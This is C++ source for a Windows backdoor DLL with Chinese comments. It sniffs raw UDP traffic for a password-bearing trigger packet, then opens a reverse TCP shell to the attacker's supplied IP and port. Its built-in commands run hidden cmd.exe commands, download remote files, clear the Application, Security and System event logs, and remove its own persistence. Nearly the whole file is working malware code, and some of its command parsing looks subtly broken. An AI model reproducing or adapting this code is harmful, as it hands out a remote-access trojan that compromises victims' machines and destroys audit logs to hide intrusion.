#pragma once
#include "Dll.h"
//包含库文件
#pragma comment(lib,"WS2_32.lib")
#pragma comment(lib,"Advapi32.lib")
#pragma comment(lib,"urlmon.lib")

 ///////////////////////////////////////////////////////////////////////
//函数声明
////////////////////////////////////////////////////////////////////////
//后门模块入口
BOOL BackDoorEntry(void);
//嗅探等待模块
BOOL Sniffer(void);
//数据包分析模块,判断是否为触发后门启动包
BOOL Analysis(const char* recvbuf);
//后门模块执行点
BOOL BackDoorExecute(LPVOID arg);
//判断命令类型函数
BOOL IsCommand(const char* str1,const char* str2);
//SHELL命令异常处理函数
BOOL ErrorOccured(char* buf,int no=0);
//清理注册表，实现自启动
BOOL RegisterClean();
//特殊SHELL命令执行函数
//SHELL命令之远程下载文件功能
BOOL UrlDown(char* cmd,char* sendBuf);
//SHELL命令之清除此后门
BOOL Dettach(char* sendBuf);
//SHELL命令之清除系统日志
BOOL LogClear(char* sendBuf=NULL);
//对命令进行异常处理
BOOL ShellExecute(SOCKET sock,char* cmd);
//CMD命令执行函数
BOOL CmdExecute(SOCKET sock,const char* buf);

//////////////////////////////////////////////////////////////////
//DLL 入门函数
////////////////////////////////////////////////////////////////
BOOL WINAPI DllMain(HMODULE hModule,DWORD dwReason,PVOID pvReserved)
{
	if(dwReason==DLL_PROCESS_ATTACH)
	{
		//动态链接库被映射到进程的地址空间
		//关闭指定dll的线程创建和退出通知
		DisableThreadLibraryCalls(hModule);
		//后门模块入口
		BackDoorEntry();
	}else if(dwReason==DLL_PROCESS_DETACH)
	{
		//动态连接库将被卸载
		//注册表清理
		RegisterClean();

		//日志清理
		LogClear();

		free(hModule);
	}
	return TRUE;
}


//////////////////////////////////////////////////////
//后门模块入口
/////////////////////////////////////////////////////
BOOL BackDoorEntry(void)
{
	CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)Sniffer,NULL,NULL,NULL);
	return TRUE;
}

/////////////////////////////////////////////////////
//嗅探等待模块
////////////////////////////////////////////////////
BOOL Sniffer(void)
{
	//DebugBreak();
	WSADATA wsa;
	char  host[128]={0};
	struct hostent *hos;
	SOCKET sock;
	char recvbuf[MAXLENGTH]={0};

	if(WSAStartup(MAKEWORD(2,2),&wsa)!=0)
	{
		return FALSE;
	}
	
	gethostname(host,sizeof(host));
	hos = gethostbyname(host);
	if(hos==NULL)
	{
		return FALSE;
	}

	//监听并捕获数据包（只捕获UDP包，因为Windows XP目前只允许发送原始UDP包，方便客户端编写）
	sock = socket(AF_INET,SOCK_RAW,IPPROTO_UDP);
	if(sock==INVALID_SOCKET)
	{
		int err = WSAGetLastError();
		return FALSE;
	}

	SOCKADDR_IN sn;
	sn.sin_family=AF_INET;
	sn.sin_port=htons(0);
	memcpy(&sn.sin_addr,hos->h_addr_list[0],hos->h_length);

	//绑定端口
	bind(sock,(PSOCKADDR)&sn,sizeof(sn));

	DWORD dwBufLen[10]={0};
	DWORD dwBufInLen[10]={0};
	DWORD dwReturn=0;
	DWORD dwReceive=0;

	WSAIoctl(sock,SIO_RCVALL,&dwBufInLen,sizeof(dwBufInLen),&dwBufLen,sizeof(dwBufLen),&dwReturn,NULL,NULL);
	while(TRUE)
	{
		memset(recvbuf,0,MAXLENGTH);

		dwReceive = recv(sock,recvbuf,MAXLENGTH,0);
		if(dwReceive<=0)
		{
			break;
		}else{
			Analysis(recvbuf);
		}
	}
	closesocket(sock);
	WSACleanup();
	
	return TRUE;
}

////////////////////////////////////////////////////////////
//数据包分析模块，判断是否为触发后门启动包
////////////////////////////////////////////////////////////
BOOL Analysis(const char* recvbuf)
{
	IP_HEADER *IpHdr;
	UDP_HEADER *UdpHdr;
	//struct in_addr addr;
	//反弹上线所需信息
	SH_ARG sh;
	
	IpHdr=(IP_HEADER*)recvbuf;
	if(IpHdr->proto!=IPPROTO_UDP)
	{
		return FALSE;
	}

	UdpHdr=(UDP_HEADER*)(recvbuf+sizeof(IP_HEADER));
	if(recvbuf+sizeof(IP_HEADER)+sizeof(UDP_HEADER)==NULL)
	{
		return FALSE;
	}

	char shStr[MAXLENGTH]={0};
	strncpy(shStr,recvbuf+sizeof(IP_HEADER)+sizeof(UDP_HEADER),MAXLENGTH-2);

	char* flag1=strchr(shStr,'|');
	char* flag2=strchr(shStr,':');

	//判断数据是否合法
	int a = (flag2-flag1);
	int b = sizeof(sh.ip);
	if(flag1==NULL||flag2==NULL||(flag2-flag1)>sizeof(sh.ip))
	{
		return FALSE;
	}

	char pwd[1024]={0};
	strncpy(pwd,shStr,flag1-shStr);

	memset(sh.ip,0,sizeof(sh.ip));
	memset(sh.port,0,sizeof(sh.port));

	flag1++;
	strncpy(sh.ip,flag1,flag2-flag1);

	flag2++;
	strncpy(sh.port,flag2,sizeof(sh.port)-1);

	if(strchr(sh.port,'\n')!=NULL)
	{
		*strchr(sh.port,'\n')='\0';
	}

	if(strcmp(PWD,pwd)==0)
	{
		DWORD threadId =1;

		LPVOID pSh=malloc(sizeof(SH_ARG));
		memcpy(pSh,&sh,sizeof(SH_ARG));

		HANDLE ThreadHandle = CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)BackDoorExecute,pSh,0,&threadId);

		Sleep(500);

		if(ThreadHandle==NULL)
		{
			return FALSE;
		}

		threadId++;

		if(threadId>20000)
		{
			threadId=1;
		}

		CloseHandle(ThreadHandle);
		return TRUE;
	}
	return FALSE;
}


BOOL BackDoorExecute(LPVOID arg)
{
	SH_ARG* pSh=(SH_ARG*)arg;
	
	SOCKET sock;
	sock=socket(AF_INET,SOCK_STREAM,IPPROTO_TCP);
	if(sock==INVALID_SOCKET)
	{
		free(pSh);
		return FALSE;
	}

	SOCKADDR_IN addr;
	addr.sin_family=AF_INET;
	addr.sin_addr.s_addr=inet_addr(pSh->ip);
	addr.sin_port=htons((u_short)atoi(pSh->port));

	//反弹连接到攻击者
	if(connect(sock,(LPSOCKADDR)&addr,sizeof(addr))==SOCKET_ERROR)
	{
		closesocket(sock);
		free(pSh);
		return FALSE;
	}

	//与Client侧strcmp(recvBuf,"BackDoor\\>")保持一致
	const char* PROMPT = "BackDoor\\>";

	//连接成功后先发一个提示符,驱动Client进入输入状态
	send(sock,PROMPT,(int)strlen(PROMPT),0);

	char cmdBuf[MAXLENGTH]={0};
	
	while(TRUE)
	{
		memset(cmdBuf,0,MAXLENGTH);

		//接收客户端下发的指令
		int len = recv(sock,cmdBuf,MAXLENGTH-1,0);
		if(len<=0)
		{
			//对端断开
			break;
		}

		//去掉末尾的\r\n
		char* cr=strrchr(cmdBuf,'\r');
		if(cr)*cr='\0';
		char* nl=strrchr(cmdBuf,'\n');
		if(nl)*nl='\0';

		//空命令：直接重发提示符，不执行
		if(cmdBuf[0]=='\0')
		{
			send(sock,PROMPT,(int)strlen(PROMPT),0);
			continue;
		}

		//执行命令,发送结果，然后重新发送提示符
		ShellExecute(sock,cmdBuf);
		send(sock,PROMPT,(int)strlen(PROMPT),0);
		

	}
	closesocket(sock);
	free(pSh);

	return TRUE;

}


///////////////////////////////////////////////////////////////////////
//对命令进行异常处理（特殊内置命令路由分发）
//内置命令列表：
//  UrlDown <url> <localpath>  - 远程下载文件
//  Dettach                    - 卸载后门
//  LogClear                   - 清除系统日志
//  RegisterClean              - 清理注册表自启动项
//  其他命令                   - 转发给CmdExecute执行CMD命令
///////////////////////////////////////////////////////////////////////
BOOL ShellExecute(SOCKET sock,char* cmd)
{
	//DebugBreak();
	if(sock==INVALID_SOCKET||cmd==NULL)
	{
		return FALSE;
	}

	char sendBuf[MAXLENGTH]={0};

	//UrlDown：远程下载文件
	if(IsCommand(cmd,"UrlDown"))
	{
		UrlDown(cmd,sendBuf);
		send(sock,sendBuf,(int)strlen(sendBuf),0);
		return TRUE;
	}

	//Dettach：卸载后门
	if(IsCommand(cmd,"Dettach"))
	{
		Dettach(sendBuf);
		send(sock,sendBuf,(int)strlen(sendBuf),0);
		return TRUE;
	}

	//LogClear：清除系统日志
	if(IsCommand(cmd,"LogClear"))
	{
		LogClear(sendBuf);
		send(sock,sendBuf,(int)strlen(sendBuf),0);
		return TRUE;
	}

	//RegisterClean：清理注册表自启动项
	if(IsCommand(cmd,"RegisterClean"))
	{
		if(RegisterClean())
		{
			strncpy(sendBuf,"RegisterClean OK!\n",MAXLENGTH-1);
		}else{
			ErrorOccured(sendBuf,2);
		}
		send(sock,sendBuf,(int)strlen(sendBuf),0);
		return TRUE;
	}

	//其他命令：作为CMD命令执行
	cmd += strlen("CMD");
	return CmdExecute(sock,cmd);
}



//////////////////////////////////////////////////////////////////
//CMD命令执行函数
//////////////////////////////////////////////////////////////////
BOOL CmdExecute(SOCKET sock, const char* buf)
{
    SECURITY_ATTRIBUTES sa;
    sa.nLength              = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle       = TRUE;

    /* ---------- 单管道 ---------- */
    HANDLE hReadPipe1 = NULL, hWritePipe1 = NULL;
    if (!CreatePipe(&hReadPipe1, &hWritePipe1, &sa, 0))
        return FALSE;

    SetHandleInformation(hReadPipe1, HANDLE_FLAG_INHERIT, 0);   /* 读端不给子进程 */

    STARTUPINFOA si;
    memset(&si, 0, sizeof(si));
    si.cb          = sizeof(si);
    si.dwFlags     = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput  = si.hStdError = hWritePipe1;

    /* ---------- 命令行：/c 后面要有空格 ---------- */
    char cmd[MAXLENGTH];
    if (_snprintf_s(cmd, sizeof(cmd), _TRUNCATE, "cmd.exe /c %s", buf) < 0)
    {
        CloseHandle(hReadPipe1);
        CloseHandle(hWritePipe1);
        return FALSE;
    }

    PROCESS_INFORMATION pInfo;
    memset(&pInfo, 0, sizeof(pInfo));
    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pInfo))
    {
        CloseHandle(hReadPipe1);
        CloseHandle(hWritePipe1);
        send(sock, "CMD Error\n", sizeof("CMD Error\n") - 1, 0);
        return FALSE;
    }

    CloseHandle(hWritePipe1);      /* 父进程必须关写端，管道才会在子进程退出后断开 */
    CloseHandle(pInfo.hThread);

    /* ---------- 边读边发，直到管道 EOF ---------- */
    while (TRUE)
    {
        DWORD dwAvail = 0;
        DWORD dwRead  = 0;

        if (!PeekNamedPipe(hReadPipe1, NULL, 0, NULL, &dwAvail, NULL))
            break;                                  /* 写端全关：输出已读完 */

        if (dwAvail == 0)
        {
            if (WaitForSingleObject(pInfo.hProcess, 0) == WAIT_OBJECT_0)
                break;                              /* 进程已退出，也没有残留数据 */
            Sleep(20);                              /* 没数据，小睡一下再看 */
            continue;
        }

        if (dwAvail > sizeof(cmd))
            dwAvail = sizeof(cmd);

        if (!ReadFile(hReadPipe1, cmd, dwAvail, &dwRead, NULL) || dwRead == 0)
            break;                                  /* EOF */

        if (send(sock, cmd, dwRead, 0) == SOCKET_ERROR)
        {
            TerminateProcess(pInfo.hProcess, 1);    /* 对端断了，别让子进程卡在管道上 */
            break;
        }
    }

    WaitForSingleObject(pInfo.hProcess, 5000);      /* 回收进程 */
    CloseHandle(pInfo.hProcess);
    CloseHandle(hReadPipe1);

    Sleep(50);      /* 让最后一段输出先被 Client 取走，主循环的提示符才不会和它粘包 */
    return TRUE;
}




///////////////////////////////////////////////////////////////////////////////
///SHELL命令之远程下载文件功能
///////////////////////////////////////////////////////////////////////////////
BOOL UrlDown(char* cmd,char* sendBuf)
{
	cmd +=strlen("UrlDown ");
	char* flag=strchr(cmd,' ');

	if(flag==NULL)
	{
		ErrorOccured(sendBuf,1);
	}
	*flag='\0';
	flag++;
	if(URLDownloadToFileA(NULL,cmd,flag,0,NULL)==S_OK)
	{
		strncpy(sendBuf,"DownLoad2File OK...\n",MAXLENGTH);
		return TRUE;
	}else{
		ErrorOccured(sendBuf);
		return FALSE;
	}
}



///////////////////////////////////////////////////////////////
//SHELL命令之清除系统日志
///////////////////////////////////////////////////////////////
BOOL LogClear(char* sendBuf)
{
	char LogName[3][16]={"AppLication","Security","System"};
	for(int i=0;i<3;i++)
	{
		HANDLE hHandle = OpenEventLogA(NULL,LogName[i]);
		if(!hHandle)
		{
			ErrorOccured(sendBuf,2);
			return FALSE;
		}
		if(ClearEventLogA(hHandle,NULL)!=TRUE)
		{
			ErrorOccured(sendBuf,2);
			return FALSE;
		}
		CloseEventLog(hHandle);
	}
	strncpy(sendBuf,"LogClear OK!\n",MAXLENGTH);
	return TRUE;
}



///////////////////////////////////////////////////////////////////////
//SHELL命令异常处理函数
//将对应错误信息写入sendBuf，供上层发送给客户端
//no: 错误类型编号
//  0 - 通用错误（附带GetLastError编号）
//  1 - 参数格式错误（命令格式不正确）
//  2 - 权限错误（操作被拒绝，如日志清除失败）
///////////////////////////////////////////////////////////////////////
BOOL ErrorOccured(char* buf,int no)
{
	if(buf==NULL)
	{
		return FALSE;
	}

	memset(buf,0,MAXLENGTH);

	switch(no)
	{
	case 0:
		{
			//通用错误，附带系统错误码
			DWORD dwErr = GetLastError();
			_snprintf(buf,MAXLENGTH-1,"[Error] Operation failed. Code: %lu\n",dwErr);
		}
		break;
	case 1:
		//参数格式错误
		strncpy(buf,"[Error] Invalid arguments. Usage: <Command> <param1> [param2 ...]\n",MAXLENGTH-1);
		break;
	case 2:
		//权限错误
		strncpy(buf,"[Error] Access denied. Administrator privileges required.\n",MAXLENGTH-1);
		break;
	default:
		strncpy(buf,"[Error] Unknown error occurred.\n",MAXLENGTH-1);
		break;
	}

	return FALSE;
}

///////////////////////////////////////////////////////////////////////
//清理注册表，取消自启动
//从HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run中
//删除本模块对应的启动项，实现卸载后不再自启动
///////////////////////////////////////////////////////////////////////
BOOL RegisterClean()
{
	//自启动注册表键路径
	const char* REG_KEY_PATH = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
	//自启动项名称，需与安装时写入的名称保持一致
	const char* REG_VALUE_NAME = "SystemService";

	HKEY hKey = NULL;
	LONG lRet = RegOpenKeyExA(
		HKEY_LOCAL_MACHINE,
		REG_KEY_PATH,
		0,
		KEY_SET_VALUE,
		&hKey
	);

	if(lRet != ERROR_SUCCESS)
	{
		return FALSE;
	}

	//删除自启动值
	lRet = RegDeleteValueA(hKey,REG_VALUE_NAME);
	RegCloseKey(hKey);

	if(lRet != ERROR_SUCCESS && lRet != ERROR_FILE_NOT_FOUND)
	{
		//ERROR_FILE_NOT_FOUND表示键值本不存在，视为成功
		return FALSE;
	}

	return TRUE;
}

///////////////////////////////////////////////////////////////////////
//SHELL命令之清除此后门
//关闭连接，清理注册表自启动项，并尝试删除本DLL文件
///////////////////////////////////////////////////////////////////////
BOOL Dettach(char* sendBuf)
{
	if(sendBuf==NULL)
	{
		return FALSE;
	}

	//获取当前DLL模块自身路径
	char szModulePath[MAX_PATH]={0};
	HMODULE hSelf = NULL;
	GetModuleHandleExA(
		GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
		(LPCSTR)Dettach,
		&hSelf
	);
	GetModuleFileNameA(hSelf,szModulePath,MAX_PATH-1);

	//清理注册表自启动项
	RegisterClean();

	//通知客户端正在卸载
	strncpy(sendBuf,"[Dettach] BackDoor is uninstalling...\n",MAXLENGTH-1);

	//延迟删除自身文件（使用MoveFileExA在系统重启时删除）
	MoveFileExA(szModulePath,NULL,MOVEFILE_DELAY_UNTIL_REBOOT);

	return TRUE;
}

///////////////////////////////////////////////////////////////////////
//判断命令类型函数
//用于判断接收到的命令是否为指定的特殊内置命令前缀
//str1: 接收到的命令字符串
//str2: 要匹配的命令名（例如"UrlDown"）
//匹配规则：str1以str2开头，且str1[len(str2)]为空格或字符串结束
///////////////////////////////////////////////////////////////////////
BOOL IsCommand(const char* str1,const char* str2)
{
	if(str1==NULL||str2==NULL)
	{
		return FALSE;
	}
	if(stricmp(str1,"cmd")==0)
	{
		return FALSE;
	}

	//前缀不匹配则返回FALSE
	if(stricmp(str1+1+strlen("shell"),str2)!=0)
	{
		return FALSE;
	}

	//前缀匹配后，后面必须是空格或字符串结束（防止前缀误匹配）
	if(str1[strlen(str1)]=='\0'||str1[strlen(str1)]==' ')
	{
		return TRUE;
	}

	return FALSE;
}